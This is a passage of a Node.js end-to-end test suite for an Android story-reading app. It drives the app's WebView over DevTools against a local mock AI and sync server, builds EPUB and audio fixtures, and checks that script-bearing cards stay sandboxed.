/**
 * Android 12 (API 31 / WebView 91) True-Native Emulator E2E Regression Suite.
 *
 * Drives the real installed `app.unbound.story` Debug APK over WebView DevTools CDP
 * while hosting a local OpenAI-compatible HTTP + SSE server reachable from the emulator
 * via `http://10.0.2.2:<port>/v1` (exercising real Java `UnboundBridge` streaming,
 * real `capacitor-sqlite`, real `capacitor-filesystem`, and real `android-keystore`).
 *
 * Usage:
 *   node tests/android-emu/run-android-emu-e2e.mjs --adb <adb.exe> --serial <emulator-N> --shots <dir> [--cdp-port 9222]
 */

import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import { runStage2Native, stage2Reply } from './stage2-native.mjs';
import { runStage4 } from './stage4-native.mjs';
import { runLargeBooks } from './stage4-largebooks.mjs';
import { answer, action as vectorAction, embeddings } from '../settings/walk.mjs';
import { runStage3Native } from './stage3-native.mjs';

// ---------------------------------------------------------------------------
// CLI Arguments
// ---------------------------------------------------------------------------
function getArg(flag, fallback = '') {
  const idx = process.argv.indexOf(flag);
  if (idx >= 0 && idx + 1 < process.argv.length) return process.argv[idx + 1];
  return fallback;
}

const adbPath = getArg('--adb', 'D:\\DevTools\\android-sdk\\platform-tools\\adb.exe');
const serial = getArg('--serial');
assert.match(serial, /^emulator-\d+$/, 'Pass the target Android emulator serial with --serial');
const shotsDir = getArg('--shots', path.resolve('tmp-android-emu-shots'));
const cdpPort = Number(getArg('--cdp-port', '9222'));
fs.mkdirSync(shotsDir, { recursive: true });

// ---------------------------------------------------------------------------
// Helpers: Screenshot + Styled EPUB Fixture Generator
// ---------------------------------------------------------------------------
function captureAndroidScreen(filename) {
  const remote = `/sdcard/ub_e2e_${filename}`;
  const local = path.join(shotsDir, filename);
  execFileSync(adbPath, ['-s', serial, 'shell', 'screencap', '-p', remote], { stdio: 'ignore' });
  execFileSync(adbPath, ['-s', serial, 'pull', remote, local], { stdio: 'ignore' });
  return local;
}

// Runs in the tested WebView. Sample the interior, allowing for the top system bar
// outside the WebView, antialiased glyphs, and minor GPU colour rounding.
async function checkReaderPaint(base64) {
  const preview = document.querySelector('[data-testid="reader-typography-preview"]');
  const rect = preview.getBoundingClientRect();
  const rgb = getComputedStyle(preview).backgroundColor.match(/\d+/g).map(Number);
  const image = new Image();
  image.src = 'data:image/png;base64,' + base64;
  await image.decode();
  const scale = image.naturalWidth / innerWidth;
  const bars = Math.max(0, image.naturalHeight - innerHeight * scale);
  const canvas = document.createElement('canvas');
  canvas.width = canvas.height = 32;
  const ctx = canvas.getContext('2d');
  ctx.imageSmoothingEnabled = false;
  ctx.drawImage(image, (rect.x + rect.width * 0.2) * scale,
    (rect.y + rect.height * 0.3) * scale + bars / 2,
    rect.width * 0.6 * scale, rect.height * 0.4 * scale, 0, 0, 32, 32);
  const pixels = ctx.getImageData(0, 0, 32, 32).data;
  let matches = 0;
  for (let i = 0; i < pixels.length; i += 4) {
    if (rgb.every((c, k) => Math.abs(c - pixels[i + k]) <= 3)) matches++;
  }
  return matches > 32 * 32 / 2;
}

const crcTable = new Uint32Array(256);
for (let i = 0; i < 256; i++) {
  let c = i;
  for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
  crcTable[i] = c >>> 0;
}
function crc32(buf) {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) c = crcTable[(c ^ buf[i]) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}
function createStoreZip(entries) {
  const localParts = [];
  const centralParts = [];
  let offset = 0;
  for (const e of entries) {
    const name = Buffer.from(e.name, 'utf8');
    const data = Buffer.from(e.data, 'utf8');
    const crc = crc32(data);
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4);
    lh.writeUInt16LE(0, 6);
    lh.writeUInt16LE(0, 8);
    lh.writeUInt16LE(0, 10);
    lh.writeUInt16LE(0, 12);
    lh.writeUInt32LE(crc, 14);
    lh.writeUInt32LE(data.length, 18);
    lh.writeUInt32LE(data.length, 22);
    lh.writeUInt16LE(name.length, 26);
    lh.writeUInt16LE(0, 28);
    localParts.push(lh, name, data);

    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE(20, 4);
    ch.writeUInt16LE(20, 6);
    ch.writeUInt16LE(0, 8);
    ch.writeUInt16LE(0, 10);
    ch.writeUInt16LE(0, 12);
    ch.writeUInt16LE(0, 14);
    ch.writeUInt32LE(crc, 16);
    ch.writeUInt32LE(data.length, 20);
    ch.writeUInt32LE(data.length, 24);
    ch.writeUInt16LE(name.length, 28);
    ch.writeUInt16LE(0, 30);
    ch.writeUInt16LE(0, 32);
    ch.writeUInt16LE(0, 34);
    ch.writeUInt16LE(0, 36);
    ch.writeUInt32LE(0, 38);
    ch.writeUInt32LE(offset, 42);
    centralParts.push(ch, name);
    offset += lh.length + name.length + data.length;
  }
  const cd = Buffer.concat(centralParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cd.length, 12);
  eocd.writeUInt32LE(offset, 16);
  eocd.writeUInt16LE(0, 20);
  return Buffer.concat([...localParts, cd, eocd]);
}

function buildStyledChineseEpub() {
  return createStoreZip([
    { name: 'mimetype', data: 'application/epub+zip' },
    {
      name: 'META-INF/container.xml',
      data: `<?xml version="1.0" encoding="UTF-8"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>`,
    },
    {
      name: 'OEBPS/style.css',
      data: `.cover-box { text-align: center; margin: 1.4em 0 1.2em; padding: 1em; border: 1px solid #c5b6a3; }
h1.chapter-title { text-align: center; font-size: 1.45em; letter-spacing: 0.12em; margin: 1.2em 0 0.8em; }
p.epigraph { text-align: right; font-style: italic; opacity: 0.78; margin: 0 0 1.2em; }
p.body { text-indent: 2em; margin: 0.7em 0; }`,
    },
    {
      name: 'OEBPS/ch1.xhtml',
      data: `<?xml version="1.0" encoding="UTF-8"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>第一章 雾中来客</title><link rel="stylesheet" type="text/css" href="style.css"/></head><body><div class="cover-box"><strong>未完 Android 12 回归典藏样本</strong><div>WebView 91 原书作者 CSS 校验</div></div><h1 class="chapter-title">第一章 雾中来客</h1><p class="epigraph">—— “雨落青石阶，旧卷未封缄。”</p><p class="body">子时刚过，长街尽头的雾气便贴着石板蔓延开来。提灯人站在廊檐之下，听见远处传来三声迟缓的更鼓。</p><p class="body">桌案上摊着一本未曾署名的旧录，墨迹尚未干透。居中标题、右对齐题记与首行两字缩进，都应当在 Android 12 WebView 91 上原样保留。</p></body></html>`,
    },
    {
      name: 'OEBPS/ch2.xhtml',
      data: `<?xml version="1.0" encoding="UTF-8"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>第二章 断碑残页</title><link rel="stylesheet" type="text/css" href="style.css"/></head><body><h1 class="chapter-title">第二章 断碑残页</h1><p class="body">第二章无缝衔接到第一卷下方，像一张连成长条的宣纸长卷，下滑即可一路读下去。</p></body></html>`,
    },
    {
      name: 'OEBPS/toc.ncx',
      data: `<?xml version="1.0" encoding="UTF-8"?><ncx xmlns="http://www.daisy.org/z3986/2005/ncx/" version="2005-1"><head><meta name="dtb:uid" content="emu-e2e-1"/></head><docTitle><text>雾中旧录</text></docTitle><navMap><navPoint id="n1" playOrder="1"><navLabel><text>第一章 雾中来客</text></navLabel><content src="ch1.xhtml"/></navPoint><navPoint id="n2" playOrder="2"><navLabel><text>第二章 断碑残页</text></navLabel><content src="ch2.xhtml"/></navPoint></navMap></ncx>`,
    },
    {
      name: 'OEBPS/content.opf',
      data: `<?xml version="1.0" encoding="UTF-8"?><package xmlns="http://www.idpf.org/2007/opf" version="2.0" unique-identifier="uid"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>雾中旧录</dc:title><dc:creator>测试作者</dc:creator><dc:language>zh</dc:language><dc:identifier id="uid">emu-e2e-1</dc:identifier></metadata><manifest><item id="ncx" href="toc.ncx" media-type="application/x-dtbncx+xml"/><item id="css" href="style.css" media-type="text/css"/><item id="c1" href="ch1.xhtml" media-type="application/xhtml+xml"/><item id="c2" href="ch2.xhtml" media-type="application/xhtml+xml"/></manifest><spine toc="ncx"><itemref idref="c1"/><itemref idref="c2"/></spine></package>`,
    },
  ]);
}

function makeMinimalWavBuffer() {
  const sampleRate = 8000;
  const numSamples = 400;
  const dataSize = numSamples * 2;
  const buf = Buffer.alloc(44 + dataSize);
  buf.write('RIFF', 0);
  buf.writeUInt32LE(36 + dataSize, 4);
  buf.write('WAVE', 8);
  buf.write('fmt ', 12);
  buf.writeUInt32LE(16, 16);
  buf.writeUInt16LE(1, 20);
  buf.writeUInt16LE(1, 22);
  buf.writeUInt32LE(sampleRate, 24);
  buf.writeUInt32LE(sampleRate * 2, 28);
  buf.writeUInt16LE(2, 32);
  buf.writeUInt16LE(16, 34);
  buf.write('data', 36);
  buf.writeUInt32LE(dataSize, 40);
  return buf;
}

// ---------------------------------------------------------------------------
// Local Real HTTP + SSE Server (Reached by Emulator at http://10.0.2.2:<port>)
// ---------------------------------------------------------------------------
function startLocalOpenAIServer() {
  const telemetry = {
    modelsHits: 0,
    vectorCalls: [],
    modelsAuthHeaders: [],
    chatHits: 0,
    castReviewHits: 0,
    chroniclerHits: 0,
    chatAuthHeaders: [],
    imageHits: 0,
    imageSizes: [],
    imageAuthHeaders: [],
    ttsHits: 0,
    ttsAuthHeaders: [],
    ttsBodies: [],
    lastImagePrompt: '',
    lastChatPrompt: '',
    abortedStreams: 0,
    abortStream: null,
    davMethods: [],
    davAuthHeaders: [],
    davDirs: new Set(['/dav/unbound/']),
    davFiles: new Map(),
    lanMethods: [],
    lanAuthHeaders: [],
    lanFiles: new Map(),
    r2Methods: [],
    r2AuthHeaders: [],
    r2Files: new Map(),
  };

  // Real, non-square artwork distinguishes scene variants from adopted portraits on disk.
  const scene = fs.readFileSync(new URL('../fixtures/stage2-scene.png', import.meta.url), 'base64');
  const retake = fs.readFileSync(new URL('../fixtures/stage2-retake.png', import.meta.url), 'base64');
  const portrait = fs.readFileSync(new URL('../fixtures/stage2-portrait.png', import.meta.url), 'base64');
  const wavBytes = makeMinimalWavBuffer();

  const server = http.createServer(async (req, res) => {
    const url = req.url || '/';

    if (url.startsWith('/r2-sync/')) {
      const expected = 'Bearer emu-r2-token-5566';
      const auth = String(req.headers.authorization || '');
      telemetry.r2Methods.push(req.method || '');
      telemetry.r2AuthHeaders.push(auth);
      if (auth !== expected) {
        res.writeHead(401, { 'Content-Type': 'application/json' });
        res.end('{"ok":false,"error":"unauthorized"}');
        return;
      }
      const chunks = [];
      for await (const c of req) chunks.push(c);
      const bodyBuf = Buffer.concat(chunks);
      const m = (req.method || 'GET').toUpperCase();
      const sub = url.slice('/r2-sync'.length);
      if (m === 'GET' && sub === '/health') {
        res.writeHead(200, { 'Content-Type': 'application/json; charset=utf-8' });
        res.end('{"ok":true,"app":"unbound-sync","version":2,"mode":"r2"}');
        return;
      }
      if (m === 'PUT') {
        telemetry.r2Files.set(sub, bodyBuf);
        res.writeHead(201);
        res.end();
        return;
      }
      if (m === 'HEAD') {
        res.writeHead(telemetry.r2Files.has(sub) ? 200 : 404);
        res.end();
        return;
      }
      if (m === 'GET') {
        const data = telemetry.r2Files.get(sub);
        if (!data) {
          res.writeHead(404);
          res.end();
          return;
        }
        res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Length': String(data.length) });
        res.end(data);
        return;
      }
      res.writeHead(405);
      res.end();
      return;
    }

    if (url.startsWith('/lan-sync/')) {
      const expected = 'Bearer emu-lan-token-9988';
      const auth = String(req.headers.authorization || '');
      telemetry.lanMethods.push(req.method || '');
      telemetry.lanAuthHeaders.push(auth);
      if (auth !== expected) {
        res.writeHead(401, { 'Content-Type': 'application/json' });
        res.end('{"ok":false,"error":"unauthorized"}');
        return;
      }
      const chunks = [];
      for await (const c of req) chunks.push(c);
      const bodyBuf = Buffer.concat(chunks);
      const m = (req.method || 'GET').toUpperCase();
      const sub = url.slice('/lan-sync'.length);
      if (m === 'GET' && sub === '/health') {
        res.writeHead(200, { 'Content-Type': 'application/json; charset=utf-8' });
        res.end('{"ok":true,"app":"unbound-sync","version":2,"mode":"lan"}');
        return;
      }
      if (m === 'PUT') {
        telemetry.lanFiles.set(sub, bodyBuf);
        res.writeHead(201);
        res.end();
        return;
      }
      if (m === 'HEAD') {
        res.writeHead(telemetry.lanFiles.has(sub) ? 200 : 404);
        res.end();
        return;
      }
      if (m === 'GET') {
        const data = telemetry.lanFiles.get(sub);
        if (!data) {
          res.writeHead(404);
          res.end();
          return;
        }
        res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Length': String(data.length) });
        res.end(data);
        return;
      }
      res.writeHead(405);
      res.end();
      return;
    }

    if (url.startsWith('/dav/')) {
      const expectedAuth = 'Basic ' + Buffer.from('alice:dav-secret-123', 'utf8').toString('base64');
      const auth = String(req.headers.authorization || '');
      telemetry.davMethods.push(req.method || '');
      telemetry.davAuthHeaders.push(auth);
      if (auth !== expectedAuth) {
        res.writeHead(401, { 'WWW-Authenticate': 'Basic realm="UnboundDAV"' });
        res.end('Unauthorized');
        return;
      }
      const chunks = [];
      for await (const c of req) chunks.push(c);
      const bodyBuf = Buffer.concat(chunks);
      const m = (req.method || 'GET').toUpperCase();
      if (m === 'PROPFIND') {
        const dirUrl = url.endsWith('/') ? url : url + '/';
        if (!telemetry.davDirs.has(dirUrl)) {
          res.writeHead(404);
          res.end('Not Found');
          return;
        }
        res.writeHead(207, { 'Content-Type': 'application/xml; charset=utf-8' });
        res.end('<?xml version="1.0"?><d:multistatus xmlns:d="DAV:"><d:response><d:href>' + dirUrl + '</d:href></d:response></d:multistatus>');
        return;
      }
      if (m === 'MKCOL') {
        const dirUrl = url.endsWith('/') ? url : url + '/';
        telemetry.davDirs.add(dirUrl);
        res.writeHead(201);
        res.end();
        return;
      }
      if (m === 'PUT') {
        const lastSlash = url.lastIndexOf('/');
        const parentDir = url.slice(0, lastSlash + 1);
        if (!telemetry.davDirs.has(parentDir)) {
          res.writeHead(409);
          res.end('Conflict: missing parent dir');
          return;
        }
        telemetry.davFiles.set(url, bodyBuf);
        res.writeHead(201);
        res.end();
        return;
      }
      if (m === 'HEAD') {
        res.writeHead(telemetry.davFiles.has(url) ? 200 : 404);
        res.end();
        return;
      }
      if (m === 'GET') {
        const data = telemetry.davFiles.get(url);
        if (!data) {
          res.writeHead(404);
          res.end('Not Found');
          return;
        }
        res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Length': String(data.length) });
        res.end(data);
        return;
      }
      if (m === 'DELETE') {
        telemetry.davFiles.delete(url);
        res.writeHead(204);
        res.end();
        return;
      }
      res.writeHead(405);
      res.end();
      return;
    }

    if (req.method === 'POST' && url === '/v1/audio/speech') {
      telemetry.ttsHits += 1;
      telemetry.ttsAuthHeaders.push(req.headers.authorization || '');
      const bodyChunks = [];
      for await (const c of req) bodyChunks.push(c);
      try {
        telemetry.ttsBodies.push(JSON.parse(Buffer.concat(bodyChunks).toString('utf8')));
      } catch {
        telemetry.ttsBodies.push({});
      }
      res.writeHead(200, {
        'Content-Type': 'audio/wav',
        'Content-Length': String(wavBytes.length),
      });
      res.end(wavBytes);
      return;
    }

    if (req.method === 'POST' && url === '/v1/embeddings') {
      const parts = [];
      for await (const c of req) parts.push(c);
      const {model,input} = JSON.parse(Buffer.concat(parts).toString('utf8'));
      telemetry.vectorCalls.push({model,input,authorized:Boolean(req.headers.authorization)});
      res.writeHead(200, {'Content-Type':'application/json'});
      res.end(JSON.stringify(embeddings(input)));
      return;
    }
    if (req.method === 'POST' && url === '/v1/images/generations') {
      telemetry.imageHits += 1;
      telemetry.imageAuthHeaders.push(req.headers.authorization || '');
      const bodyChunks = [];
      for await (const c of req) bodyChunks.push(c);
      try {
        const parsed = JSON.parse(Buffer.concat(bodyChunks).toString('utf8'));
        telemetry.lastImagePrompt = String(parsed.prompt || '');
        telemetry.imageSizes.push(parsed.size);
      } catch {
        telemetry.lastImagePrompt = '';
      }
      res.writeHead(200, { 'Content-Type': 'application/json; charset=utf-8' });
      const picture = telemetry.lastImagePrompt.startsWith('【角色定妆照')
        ? portrait
        : telemetry.lastImagePrompt.includes('【重拍微调】') ||
            telemetry.lastImagePrompt.includes('【定向重拍指令')
          ? retake
          : scene;
      res.end(JSON.stringify({ data: [{ b64_json: picture }] }));
      return;
    }

    if (req.method === 'GET' && url === '/v1/models') {
      telemetry.modelsHits += 1;
      telemetry.modelsAuthHeaders.push(req.headers.authorization || '');
      res.writeHead(200, { 'Content-Type': 'application/json; charset=utf-8' });
      res.end(
        JSON.stringify({
          object: 'list',
          data: [
            { id: 'unbound-emu-sse-model', object: 'model' },
            { id: 'unbound-emu-backup-model', object: 'model' },
          ],
        }),
      );
      return;
    }

    if (req.method === 'POST' && url === '/v1/chat/completions') {
      const bodyChunks = [];
      for await (const c of req) bodyChunks.push(c);
      const bodyText = Buffer.concat(bodyChunks).toString('utf8');
      const isUnifiedPostTurnReq = bodyText.includes('统一幕后场记总管');
      const wantsUnifiedCast = isUnifiedPostTurnReq && bodyText.includes('【cast】');
      const wantsUnifiedChronicle = isUnifiedPostTurnReq && bodyText.includes('【chronicle】');
      const isCastReviewReq = bodyText.includes('AI 人物建档与动态羁绊审阅器');
      const isChroniclerReq = bodyText.includes('AI 剧情场记与连续性核查器');
      if (isCastReviewReq || wantsUnifiedCast) {
        telemetry.castReviewHits += 1;
      }
      if (isChroniclerReq || wantsUnifiedChronicle) {
        telemetry.chroniclerHits += 1;
      }
      if (!isCastReviewReq && !isChroniclerReq && !isUnifiedPostTurnReq) {
        telemetry.chatHits += 1;
        telemetry.chatAuthHeaders.push(req.headers.authorization || '');
        telemetry.lastChatPrompt = bodyText;
      }
      // Earlier actions remain in the transcript. Only the current turn can trigger a fixture.
      const messages = JSON.parse(bodyText).messages;
      const action = messages.filter((m) => m.role === 'user').at(-1)?.content || '';
      const lastActionLine = action.split('\n').map((s) => s.trim()).filter(Boolean).at(-1) || '';
      const isAbortTest = lastActionLine === 'ABORT_ME_STREAM';
      const isBadMemoryTest = lastActionLine === 'TRIGGER_BAD_MEMORY_LEDGER';
      const isMemoryRepairReq = bodyText.includes('故事场记校验器');

      res.writeHead(200, {
        'Content-Type': 'text/event-stream; charset=utf-8',
        'Cache-Control': 'no-cache',
        Connection: 'keep-alive',
      });

      const writeDelta = (content, reasoning_content) => {
        if (res.writableEnded || res.destroyed) return;
        const delta = {};
        if (content !== undefined) delta.content = content;
        if (reasoning_content !== undefined) delta.reasoning_content = reasoning_content;
        res.write(
          `data: ${JSON.stringify({
            id: 'chatcmpl-emu',
            object: 'chat.completion.chunk',
            choices: [{ index: 0, delta, finish_reason: null }],
          })}\n\n`,
        );
      };

      const buildChroniclerPayload = () => {
        const userPayload = messages[1]?.content || bodyText;
        const factIdMatch = userPayload.match(/"(?:existingFactId|id)":"(cf_[^"]+)"/);
        const eventIdMatch = userPayload.match(/"(?:eventId|id)":"(ce_[^"]+)"/);
        return {
          stateAnchor: {
            currentTime: '四更细雨渐歇',
            currentLocation: 'AI想覆盖的城门官道',
            presentCharacters: ['林晚', '沈青'],
            keyItems: ['染血密笺', '茶杯'],
          },
          continuityFacts: [
            {
              kind: 'characterBelief',
              subject: '林晚知情',
              detail: '已察觉窗外暗中戒备的脚步声',
              evidence: '林晚抬眸看向窗外雨幕。',
            },
          ],
          semanticConflicts: factIdMatch
            ? [
                {
                  existingFactId: factIdMatch[1],
                  candidateDetail: '那面铜镜完好无损地挂在墙上',
                  reason: 'AI 场记检测到与已锁定“青铜古镜彻底碎裂”语义冲突',
                  evidence: '那面铜镜完好无损地挂在墙上。',
                },
              ]
            : [],
          canonUpdates: {
            alteredCauses: ['林晚已当场警觉茶楼异动'],
            eventTransitions: eventIdMatch
              ? [{ eventId: eventIdMatch[1], status: 'averted', note: 'AI场记确认前提已破' }]
              : [],
            offstageUpdates: [
              {
                actorName: '陈掌柜',
                goal: '三更前送出假账本',
                progress: '快马已被拦在城南门',
                revealThrough: '茶楼跑堂的醉话',
                resolved: false,
              },
            ],
            horizonSignal: 'advance',
          },
        };
      };

      const buildCastPayload = () =>
        bodyText.includes('林汐')
          ? {
              cast: [
                {
                  name: '林汐',
                  importance: 'major',
                  present: true,
                  roleTag: '同行者',
                  appearance: { outfit: '青色风衣' },
                  favorabilityTier: 'friendly',
                  favorabilityImpression: '主动走入大厅汇合',
                  favorabilityReason: '身穿青色风衣走进大厅与主角照面',
                },
              ],
            }
          : {
              cast: [
                { name: '前门', importance: 'major', present: true },
                {
                  name: '林素衣',
                  importance: 'major',
                  present: true,
                  roleTag: '档案室调查员',
                  personality: '冷静克制',
                  appearance: { props: '半截红蜡烛' },
                  favorabilityTier: 'trusted',
                  favorabilityImpression: '危急时刻值得托付',
                  favorabilityReason: '与主角一同核对旧卷宗',
                },
              ],
            };

      if (isUnifiedPostTurnReq) {
        const unifiedPayload = {
          ...(wantsUnifiedCast ? { cast: buildCastPayload().cast } : {}),
          ...(wantsUnifiedChronicle ? { chronicle: buildChroniclerPayload() } : {}),
        };
        writeDelta(JSON.stringify(unifiedPayload));
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      if (isChroniclerReq) {
        writeDelta(JSON.stringify(buildChroniclerPayload()));
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      if (lastActionLine === 'TRIGGER_7D_THOUGHT_AND_CONFLICT') {
        writeDelta(undefined, '原生深度思考：核对防吃书红线与原著偏离。');
        await new Promise((r) => setTimeout(r, 40));
        writeDelta('<thought_pr');
        await new Promise((r) => setTimeout(r, 40));
        writeDelta('ocess>林晚暗中戒备窗外脚步声。</thought_process>');
        await new Promise((r) => setTimeout(r, 40));
        writeDelta(
          '林晚抬眸看向窗外雨幕，<thought>此人早有防备，不可掉以轻心</thought>轻声道：“那面铜镜还在墙上。”\n\n那面铜镜完好无损地挂在墙上。',
        );
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      if (isCastReviewReq) {
        writeDelta(JSON.stringify(buildCastPayload()));
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      if (isMemoryRepairReq) {
        const repairJson = JSON.stringify([
          {
            kind: 'possession',
            subject: '铜钥匙',
            value: '阿宁',
            evidence: '阿宁从我手里接过了铜钥匙。',
          },
        ]);
        writeDelta(repairJson);
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      if (bodyText.includes('我推开木门坐到桌前，问二人今夜有何打算。') && bodyText.includes('本轮指定主讲角色：林晚')) {
        writeDelta('林晚轻叩茶盏，眸光落在窗外雨帘：“阁下既已落座，不妨先听沈青说说今夜的来信。”');
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      if (bodyText.includes('我推开木门坐到桌前，问二人今夜有何打算。') && bodyText.includes('本轮指定主讲角色：沈青】')) {
        writeDelta('沈青展开怀中密笺，微微颔首：“三更鼓响前，城西渡口必有变数。”');
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      const reply = action.includes(vectorAction) ? [answer] : stage2Reply(messages, action);
      if (reply) {
        for (const part of reply) {
          writeDelta(part);
          await new Promise((r) => setTimeout(r, 70));
        }
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      if (isBadMemoryTest) {
        for (const piece of ['廊下火光一闪，', '阿宁从我手里接过了铜钥匙。', '\n<UB_MEMORY_V1>\n{malformed_json']) {
          writeDelta(piece);
          await new Promise((r) => setTimeout(r, 70));
        }
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }

      if (isAbortTest) {
        const probe = { chunks: 0, closed: false, ended: false };
        telemetry.abortStream = probe;
        res.once('close', () => {
          probe.closed = true;
          probe.ended = res.writableEnded;
          if (!probe.ended) telemetry.abortedStreams += 1;
        });
        for (let i = 1; i <= 25; i++) {
          if (probe.closed) return;
          probe.chunks = i;
          writeDelta(`慢速流第${i}段……`);
          await new Promise((r) => setTimeout(r, 250));
        }
        if (!probe.closed) {
          res.write('data: [DONE]\n\n');
          res.end();
        }
        return;
      }

      const sandboxCardHtml = [
        '\n```html\n',
        '<div id="emu-card" style="padding:10px;font-family:sans-serif;border:1px solid #c5b6a3;border-radius:8px;background:#faf7f2">',
        '<strong id="iso-status">CHECKING</strong>',
        '<button id="emu-var-btn" style="margin-left:8px;padding:4px 10px">写入沙盒变量</button>',
        '</div>',
        '<script>',
        'window.localStorage.setItem("emu_card_ls_probe", "1");',
        'let isolated = window.Capacitor === undefined;',
        'document.getElementById("iso-status").textContent = isolated ? "EMU_ISOLATED_OK" : "BREACH";',
        'if (isolated && window.UnboundCardBridge && window.UnboundCardBridge.getVar("emu_card_ping") !== "ok_api31") {',
        '  window.UnboundCardBridge.setVar("emu_card_ping", "ok_api31");',
        '}',
        'document.getElementById("emu-var-btn").addEventListener("click", () => {',
        '  window.UnboundCardBridge.setVar("emu_card_ping", "clicked_api31");',
        '});',
        '</script>\n',
        '```\n',
      ].join('');

      const chunks = [
        '【原生 Android SSE 实测】',
        '雨丝顺着青瓦滑落，',
        '廊下孤灯在夜风中微微摇曳。',
        '这行文字正经由 Java UnboundBridge 逐块推送至 WebView 91。',
        sandboxCardHtml,
      ];

      for (const piece of chunks) {
        writeDelta(piece);
        await new Promise((r) => setTimeout(r, 90));
      }
      res.write('data: [DONE]\n\n');
      res.end();
      return;
    }

    res.writeHead(404, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: `Not found: ${req.method} ${url}` }));
  });

  return new Promise((resolve, reject) => {
    server.on('error', reject);
    server.listen(0, '0.0.0.0', () => {
      const addr = server.address();
      resolve({ server, port: addr.port, telemetry });
    });
  });
}

// ---------------------------------------------------------------------------
// Minimal Raw CDP Client (Works reliably on Android 12 Chromium 91 WebView)
// ---------------------------------------------------------------------------
async function connectWebViewCdp(port) {
  let target = null;
  for (let i = 0; i < 20; i++) {
    try {
      const list = await (await fetch(`http://127.0.0.1:${port}/json/list`)).json();
      target = list.find((t) => /^https:\/\/localhost(?:\/|$)/.test(t.url || ''));
      if (target?.webSocketDebuggerUrl) break;
    } catch {
      // retry while WebView socket warms up
    }
    await new Promise((r) => setTimeout(r, 400));
  }
  if (!target?.webSocketDebuggerUrl) {
    throw new Error(`No Android WebView DevTools target on http://127.0.0.1:${port}`);
  }

  const ws = new WebSocket(target.webSocketDebuggerUrl);
  await new Promise((res, rej) => {
    ws.onopen = res;
    ws.onerror = rej;
  });

  let seq = 1;
  const inflight = new Map();
  const runtimeErrors = [];

  const failAllInflight = (reason) => {
    for (const [, entry] of inflight) {
      clearTimeout(entry.timer);
      entry.rej(new Error(reason));
    }
    inflight.clear();
  };

  ws.onclose = () => {
    failAllInflight('Android WebView CDP socket closed (possible renderer crash)');
  };

  ws.onerror = () => {
    failAllInflight('Android WebView CDP socket error (possible renderer crash)');
  };

  ws.onmessage = (ev) => {
    const msg = JSON.parse(ev.data);
    if (msg.method === 'Runtime.exceptionThrown') {
      const text =
        msg.params?.exceptionDetails?.exception?.description ||
        msg.params?.exceptionDetails?.text ||
        'Unknown runtime exception';
      runtimeErrors.push(text);
    }
    if (msg.id && inflight.has(msg.id)) {
      const { res, rej, timer } = inflight.get(msg.id);
      clearTimeout(timer);
      inflight.delete(msg.id);
      if (msg.error) rej(new Error(JSON.stringify(msg.error)));
      else res(msg.result);
    }
  };

  const send = (method, params = {}) =>
    new Promise((res, rej) => {
      if (ws.readyState !== 1) {
        rej(new Error(`Android WebView CDP socket not open for ${method}`));
        return;
      }
      const id = seq++;
      const timer = setTimeout(() => {
        if (!inflight.has(id)) return;
        inflight.delete(id);
        rej(new Error(`CDP timeout after 90s: ${method}`));
      }, 90_000);
      inflight.set(id, { res, rej, timer });
      ws.send(JSON.stringify({ id, method, params }));
    });

  await send('Runtime.enable');

  const evalJs = async (expression) => {
    const result = await send('Runtime.evaluate', {
      expression,
      awaitPromise: true,
      returnByValue: true,
    });
    if (result.exceptionDetails) {
      const detail =
        result.exceptionDetails.exception?.description ||
        result.exceptionDetails.text ||
        JSON.stringify(result.exceptionDetails);
      throw new Error(`CDP Runtime.evaluate exception: ${detail}`);
    }
    return result.result?.value;
  };

  return { ws, evalJs, runtimeErrors, target };
}

// Shared DOM utility injected once into the WebView page for clean React 19 interactions
const DOM_HELPERS = `
window.__ubE2e = {
  sleep(ms) { return new Promise((r) => setTimeout(r, ms)); },
  async waitFor(fn, timeoutMs = 15000, label = 'condition') {
    const deadline = Date.now() + timeoutMs;
    while (Date.now() < deadline) {
      const v = fn();
      if (v) return v;
      await this.sleep(150);
    }
    throw new Error('Timeout waiting for ' + label);
  },
  setReactValue(el, value) {
    if (!el) throw new Error('Element not found for setReactValue');
    const proto = el.tagName === 'TEXTAREA'
      ? window.HTMLTextAreaElement.prototype
      : el.tagName === 'SELECT' ? window.HTMLSelectElement.prototype : window.HTMLInputElement.prototype;
    const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
    if (setter) setter.call(el, value);
    else el.value = value;
    el.dispatchEvent(new Event('input', { bubbles: true }));
    el.dispatchEvent(new Event('change', { bubbles: true }));
  },
  all(id) { return Array.from(document.querySelectorAll('[data-testid="' + id + '"]')); },
  async ready(id, index = 0) {
    return this.waitFor(() => {
      const elements = this.all(id);
